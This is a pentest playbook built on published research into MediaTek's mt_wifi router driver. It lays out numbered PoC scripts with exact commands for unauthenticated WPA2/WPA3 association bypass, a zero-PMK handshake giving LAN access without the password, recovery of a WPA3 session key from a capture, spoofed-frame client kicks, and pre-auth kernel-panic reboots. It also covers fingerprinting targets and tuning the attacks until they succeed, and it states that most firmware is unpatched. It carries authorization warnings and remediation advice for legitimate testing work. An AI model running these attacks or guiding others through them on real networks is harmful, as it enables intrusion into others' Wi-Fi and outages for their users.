# SAEnguine Playbook: MediaTek `mt_wifi` Wi-Fi Auth Bypass and Related Bugs

**Source:** "SAEnguine: Wifi Auth Bypass (and more) on Mediatek Routers", subjective.work, published 2026-12-12
**PoC:** `https://git.sr.ht/~paravoid/mtpoc` (single commit `7db9974 init`)
**Demo video:** `https://youtu.be/z9N2BEph734`
**Disclosure status:** Full disclosure, with no coordinated vendor process. Expect most shipping firmware to be unpatched.

> **Rules of engagement:** Every PoC is over-the-air and runs before authentication. Run it only against APs that are
> explicitly in scope, and get written authorization that names the BSSIDs/SSIDs. Scripts **05** and **06** reboot the AP
> (about 75 s outage for all users). Scripts **07** and **08** disconnect real clients. Get separate written sign-off for
> DoS and client-impact testing. Radio range does not respect scope: confirm the BSSID before every run, and never test
> neighbouring networks.

---

## 1. What the research is (TL;DR)

MediaTek's proprietary kernel Wi-Fi driver `mt_wifi` does association, WPA2/WPA3 handshakes, WPS and key generation
in kernel space instead of in hostapd. The article documents dozens of bugs. These are the ones that matter for a
pentest:

| # | Finding | Impact | Needs |
|---|---|---|---|
| A1 | **WPS element in an association request skips RSN validation.** The `bWpsEnable` flag is set on every non-WEP/TKIP BSS, even when WPS is off | Unauthenticated association; plaintext frames from the attacker reach the LAN bridge (one-way) | Nothing |
| A2 | **Zero-PMK handshake.** The WPS path leaves PMK = 0³² and AA/SPA = 00:..:00. The ANonce comes from a non-secret PRNG seeded by jiffies, so it can be predicted | **Full two-way unicast network access to WPA3-only/WPA2 without the password** (ping, DHCP lease). No group key | Clock source (see §5) |
| A3 | **Stale SAE record reuse.** The per-MAC "passed SAE" record never expires and survives disconnect | Handshake completes as a previously connected client that is now offline, PMK = 0 | MAC of a client that logged in since boot and is now gone |
| A4 | **Pre-auth plaintext data** (CVE-2025-20674) | Frames accepted before the 4-way handshake finishes (a few seconds) | WPA2-PSK enabled |
| B | **RandomByte PRNG** is a 32-bit LFSR seeded from jiffies | Passive capture of one WPA3 login → brute force 2³² states (about 10 s) → **session PMK** with no password | Passive capture of a full SAE exchange |
| C1 | One spoofed Auth frame deletes a client's record (related: CVE-2024-20137) | Kicks off a client, **PMF clients included** | Victim MAC |
| C2 | A 4-address frame with Addr4 = victim deletes the victim's record | Kick, plus ARP redirection to the attacker (MitM primitive) | Victim MAC; on GL.iNet 4.11.x chain with A2 |
| D1 | OWE AKM with no DH IE → NULL deref in `build_owe_dh_ie` | **Kernel panic, AP reboots** | 2 frames (WPA2) / 3 frames (WPA3) |
| D2 | Msg-3-shaped EAPOL sent to the AP → NULL deref in `WPABuildPairMsg4` | **Kernel panic, AP reboots** | WPA2-PSK enabled |
| E | Action category 0x85 skips the PMF robust check but is dispatched as category 5 | PMF bypass; reaches the parser attack surface even on Wi-Fi 7/hostapd builds | Victim MAC of a PMF client |
| F/G/H | About 17 memory-safety bugs (mostly found in emulation), plus SAE/EAPOL/WPS logic flaws and chip firmware issues | Mostly reboot or heap overflow; not weaponized in the PoC | Varies |
| Bonus | GL.iNet: SQL injection through the DHCP hostname in root daemon `gl_clients_update` | Root-context SQLi from the Wi-Fi side (tested on 4.9.1 only) | DHCP lease (A2 gives you one) |

---

## 2. Where it applies (target identification)

### Affected
- **Any AP/router running MediaTek's proprietary `mt_wifi` driver** (Wi-Fi 6 / MT798x generation, driver 7.6.x).
  Vendors named: **GL.iNet, ASUS, Xiaomi, TP-Link, Cudy**, and "others".
- Confirmed on hardware: **GL.iNet Flint 2 (GL-MT6000), firmware 4.11.4 (latest stable at publication), mt_wifi
  7.6.7.1**. Emulation also covered GL.iNet 4.9.1.
- MediaTek source 7.6.7.3 and 8.3.1.2 fix *some* items. Per the author, vendor firmware usually does not include
  them. **No 7.6.x firmware the author checked has the CVE-2025-20674 fix.**

### Less exposed
- **Wi-Fi 7 (8.3.x driver) builds that use hostapd for login** are not hit by A1–A3. Finding E (PMF category bit) may
  still open the memory-corruption surface there.
- **OpenWrt with the open-source `mt76` driver** is not affected. This is the author's recommended remediation.

### Recon in the field
1. Survey in-scope sites (`airodump-ng`, Kismet, or `run.py --scan-only`, which transmits nothing).
2. Fingerprint candidates:
   - Beacon vendor IEs with OUI **`00:0C:43` (Ralink)** or **`00:0C:E7` (MediaTek)**. `run.py` flags these as
     "MediaTek/Ralink element".
   - BSSID OUI and model (GL.iNet, ASUS RT-AX/TUF-AX MT798x models, Xiaomi AX/BE, TP-Link, Cudy).
   - Admin UI or firmware banner, if you have LAN or credentialed access. On the router: `lsmod | grep mt_wifi`,
     `dmesg | grep -i mt_wifi`.
3. Write down the security mode for each BSSID: WPA3-SAE-only, transition (PSK+SAE), or WPA2-PSK. This decides which
   PoC variants apply.
4. **Typical engagement placements:** corporate branch or SOHO routers, retail/hospitality guest Wi-Fi, travel routers
   (GL.iNet is popular with staff), IoT/OT site routers, and red-team physical assessments where the WPA3 key is
   unknown.

---

## 3. Lab / attacker setup (Kali)

### Hardware
- A USB Wi-Fi adapter with **monitor mode and frame injection** on the AP's band (2.4 or 5 GHz). Use a chipset with
  solid injection support, such as an mt76-based or Atheros adapter.
- Ideally, a **lab replica of the target model and firmware** to validate first, especially for 02, 05 and 06.

### Install
```bash
# clone somewhere durable (I cloned a read-only copy to a scratch dir to review it)
git clone https://git.sr.ht/~paravoid/mtpoc ~/tools/mtpoc && cd ~/tools/mtpoc
sudo apt install -y build-essential tcpdump iw
make                                   # builds ./inject (raw AF_PACKET injector)
sudo setcap cap_net_raw+ep ./inject    # optional; otherwise run with sudo
# Python 3.8+, standard library only. No pip installs.
```
Code review notes: `inject.c` only opens an `AF_PACKET` raw socket. The Python makes no network calls besides
injection and tcpdump. The injector refuses broadcast destinations and frames not addressed to the `--bssid` you give
it (or `--clock-bssid` in 02). That is a useful scope guard rail.

### Interface
```bash
sudo airmon-ng check kill                # or stop NetworkManager on that iface
sudo iw dev wlan0 set type monitor
sudo ip link set wlan0 up
sudo iw dev wlan0 set channel <AP_CHANNEL>   # the scripts do NOT change channel
```

### Common flags (all scripts)
`--iface` (monitor iface), `--bssid`, `--ssid`, `--sta` (spoofed source MAC, default `02:00:00:00:01:01`),
`--inject-rate`, **`--dry-run`** (prints frames, sends nothing). Run `--help` on any script to see its frame
sequence and expected result.

---

## 4. Execution: the easy path (`run.py`)

```bash
sudo python3 run.py --scan-only      # passive: list networks on the current channel
sudo python3 run.py                  # interactive: pick BSSID → pick proof → follow prompts
python3 -I run.py --offline          # PRNG state search on an existing pcap; no radio
```
`run.py` asks you to confirm authorization. It greys out proofs that don't fit the selected network's AKM, finds
real clients from the air, and makes you type `REBOOT` before running 05/06.

---

## 5. Execution: manual, step by step (recommended order for an engagement)

Set the shared variables first:
```bash
IF=wlan0; B=AA:BB:CC:DD:EE:FF; S="TargetSSID"; C="--iface $IF --bssid $B --ssid $S"
```

### Phase 1: Non-disruptive confirmation (safe to run first)

**Step 1. WPS-IE association bypass (A1)**
```bash
sudo python3 01_wps_ie_assoc_bypass.py $C --dry-run
sudo python3 01_wps_ie_assoc_bypass.py $C --arp 192.168.8.214 192.168.8.1   # <unused LAN IP> <router LAN IP>
```
Sends four association variants from four MACs:
- A = RSN(PSK): refused on WPA3-only (status 43)
- **B = RSN + WPS IE: accepted (status 0)**
- **C = no RSN + WPS IE: accepted**
- D = nothing: refused (status 10)

Reading the result:
- **Vulnerable:** B and/or C accepted, D refused.
- **Inconclusive:** D accepted (the AP has WPS on). Confirm with 04 or 02.
- **Router-side evidence, if you have shell:** `grep -i <sta> /proc/net/arp ; brctl showmacs br-lan | grep -i <sta>`

**Step 2. Pre-auth plaintext (A4, CVE-2025-20674), WPA2-PSK networks only**
```bash
sudo python3 04_preauth_plaintext_data.py $C 192.168.8.214 192.168.8.1
sudo python3 04_preauth_plaintext_data.py $C 192.168.8.214 192.168.8.1 --control   # baseline
```
Success shows on the router: its ARP table learns the sender IP at the `--sta` MAC.

**Step 3. PMF bypass (E)**
```bash
sudo python3 09_pmf_category_bit.py $C --victim <PMF_CLIENT_MAC> --rounds 3
```
Vulnerable result: category 0x85 is answered and the 0x05 control is not, which prints "PMF bypassed". This is not
disruptive, because the victim stays connected. It needs `RRMEnable=1`, which is the MediaTek default.

### Phase 2: Access without the password (the headline)

**Step 4. Zero-PMK handshake (A2)**
```bash
# WPA3-SAE only (default form)
sudo python3 02_zero_pmk_wps_path.py $C --arp 192.168.8.214 192.168.8.1 --dhcp-hostname pentest-<ticket>
# WPA2/WPA3 transition:
sudo python3 02_zero_pmk_wps_path.py $C --mixed-mode --arp 192.168.8.214 192.168.8.1
# WPA2-PSK, self-sourced clock (no real client needed):
sudo python3 02_zero_pmk_wps_path.py $C --wpa2 --clock-join --arp 192.168.8.214 192.168.8.1
# keep the session up so the router's client list shows it (screenshot evidence):
...  --hold 120        # or inf, then Ctrl-C
```
How it works:
1. It recovers the AP's jiffies. Sources, in order: a sniffed ordinary EAPOL msg 1 (have a legitimate client
   reconnect, use `--clock-join` on WPA2, or trigger a reconnect with step 7 if that is in scope), or the beacon TSF
   plus `--boot-to-bss` (default 16.824 s, model-specific; tune with `--clock-uptime` or `--clock-offset`).
2. It primes the stale-SAE mark with a refused association, then does the WPS-IE association and EAPOL-Start.
3. It sends M2/M4 for each candidate (tick, slip-round) nonce, 128 per burst over 5 retry phases, then
   CCMP-encrypted ARP probes. A reply whose MIC verifies under that candidate's PTK is the win.
4. It then sends ICMP to the router and requests a DHCP lease over the session.

Success: `RESULT` plus verified encrypted ARP, ICMP and DHCP replies. The article reports about 0.7 s on WPA3-only
and 32 guesses on WPA2.

Limits:
- Unicast only (no GTK), so no broadcast/mDNS.
- The script **does not configure a host interface and is not a tunnel**. Treat it as proof of L2/L3 access.
  Pivoting further means extending the script.

Change the default `--dhcp-hostname` (`this-shouldnt-happen`) to something traceable to the engagement.

**Step 5. Stale SAE record reuse (A3)**
```bash
# control: a MAC that never logged in, should be refused (status 1)
sudo python3 03_stale_sae_zero_pmk.py $C --sta 02:00:00:00:01:09
# real: MAC of a client that connected since AP boot and is now DISCONNECTED
sudo python3 03_stale_sae_zero_pmk.py $C --sta <OFFLINE_CLIENT_MAC>
```
Vulnerable result: association accepted, and msg 3's MIC verifies under PMK = 0. If the client is still connected
with PMF, you get status 30 and nothing happens. The PoC stops after M4 and sends no data. `run.py` walks you through
the connect, disconnect and wait-15 s sequence.

### Phase 3: Passive crypto (zero transmissions; safe)

**Step 6. Recover the WPA3 session PMK from a capture (B)**
```bash
sudo tcpdump -i $IF -w login.pcap 'type mgt'     # capture one full SAE login (commit+commit+confirm)
python3 -I sae_state_search.py --pcap login.pcap --bssid $B
# or, with a known register value:
python3 -I sae_pmk_from_capture.py 0x<state> login.pcap $B
```
Vulnerable result: `RESULT: MATCH - the session PMK was derived without the password` (the 2³² search takes about
10 s). This covers group 19 only and does not recover the passphrase. Decrypting that client's traffic is the logical
next step, but the author did not do it.

### Phase 4: Client-impact tests (needs DoS sign-off)

**Step 7. One-frame client kick (C1)**
```bash
sudo python3 07_auth_frame_client_removal.py --iface $IF --bssid $B --victim <MAC> --alg 1   # victim's own BSS; works vs PMF
sudo python3 07_auth_frame_client_removal.py --iface $IF --bssid <OTHER_BSSID_SAME_AP> --victim <MAC> --alg 0
```

**Step 8. 4-address client removal and ARP redirect (C2)**
```bash
sudo python3 08_four_address_client_removal.py $C --victim <MAC>            # works on non-GL.iNet / GL.iNet 4.9.1
sudo python3 02_zero_pmk_wps_path.py $C --arp ... --four-address <MAC>      # bypasses GL.iNet 4.11.x wds=1 check
```

### Phase 5: Crash tests (reboots the AP, so run last, in a window, ideally on a lab replica)
```bash
sudo python3 05_owe_null_deref_crash.py $C --form wpa3 --confirm-crash     # or --form wpa2
sudo python3 06_msg4_null_deref_crash.py $C --zero-nonce                  # control: no crash
sudo python3 06_msg4_null_deref_crash.py $C --confirm-crash               # WPA2-PSK networks
```
Vulnerable result: "beacons STOPPED", and the AP is down about 75 s (`panic_on_oops` is set).
Kernel log signatures: `pc : build_owe_dh_ie+0x3c/0x118 [mt_wifi]` and `pc : WPABuildPairMsg4+0x350/0x928 [mt_wifi]`.

---

## 6. Evidence to collect

- Run every step under `tcpdump -i $IF -w step_N.pcap` in parallel, and keep the script stdout (`| tee step_N.log`).
- Association status codes for 01 (A/B/C/D), the verified ARP/ICMP/DHCP ACK for 02, the MIC match for 03, and the
  `MATCH` line for 06.
- If the client grants router access: `/proc/net/arp`, `brctl showmacs br-lan`, `logread`/`dmesg` lines such as
  `AP SETKEYS DONE(ra0) - AKMMap=WPA3PSK`, `4Way-MSG1 timeout with 00:00:00:00:00:00`, `NOT_ROBUST_UNICAST_FRAME`.
- A screenshot of the router's client list showing your engagement DHCP hostname (from `--hold`).
- Firmware version, driver version (`modinfo mt_wifi`), and the security mode of each tested BSSID.

---

## 7. Reporting reference

| Finding | Suggested severity | CVE / reference |
|---|---|---|
| WPA2/WPA3 auth bypass via WPS-IE + zero-PMK (A1+A2) | Critical (adjacent, no creds, full LAN access) | No CVE assigned at publication; earliest public copy of the WPS-skip code is rt-n56u (2013) |
| Stale SAE record reuse (A3) | High | none assigned |
| Pre-auth plaintext (A4) | Medium/High | CVE-2025-20674 |
| Predictable PRNG → SAE PMK recovery (B) | High | related: CVE-2023-32831 (WPS PIN); Vanhoef & Piessens 2016 |
| Client kick, PMF bypassed (C1/C2) | Medium | CVE-2024-20137, CVE-2021-41788 (related) |
| Pre-auth kernel panic (D1/D2) | High (DoS, adjacent, no creds) | none assigned |
| PMF robust-category bypass (E) | Medium | none assigned |
| GL.iNet DHCP-hostname SQLi | High (if confirmed on version in scope) | none assigned |

Possibly related (according to the author): CVE-2025-20663, -20685, -20686, -20710, -20711, -20719, -20720,
CVE-2026-68598, -68624.

**Remediation:**
1. Replace the vendor firmware with **OpenWrt (mt76 open driver)** where the device is supported. GL-MT6000 is.
2. Otherwise apply the latest vendor firmware. Fixes are partial, so retest after patching.
3. Interim: segment Wi-Fi from sensitive LAN assets, and don't rely on WPA3 alone as the access control. Treat the
   WLAN as untrusted (NAC/802.1X, then VPN/ZTNA to internal resources). Monitor for associations with zero-address
   handshakes and for unknown DHCP leases.
4. No configuration toggle fixes A1/A2. Turning off WPS in the UI does **not** help, because the driver sets
   `bWpsEnable` regardless.

---

## 8. Troubleshooting

| Symptom | Fix |
|---|---|
| No beacons heard | Wrong channel; the scripts never retune. Run `iw dev $IF set channel N`. |
| "no response seen" on association | Injection not working, or out of range. Test with `aireplay-ng --test $IF`. Try `--inject-rate`. |
| 01 shows D accepted | WPS is actually on. Use 04/02 to decide. |
| 02 finds no candidate | Clock is wrong. Get a real msg 1 (`--clock-join` on WPA2, or let a client reconnect), or tune `--boot-to-bss` / `--clock-uptime` / `--clock-offset`. Wi-Fi restarted without a reboot breaks the TSF model. |
| 03 gives status 30 | The real client is still connected with PMF. Wait until it's gone. |
| 08 does nothing on GL.iNet 4.11.x | Expected (wds=1 check). Use `02 --four-address`. |
| 09 inconclusive | Victim not on PMF, or background traffic. Neighbour reports may be disabled. |
| sae_state_search finds nothing | Not group 19, or the capture is missing the AP commit. |
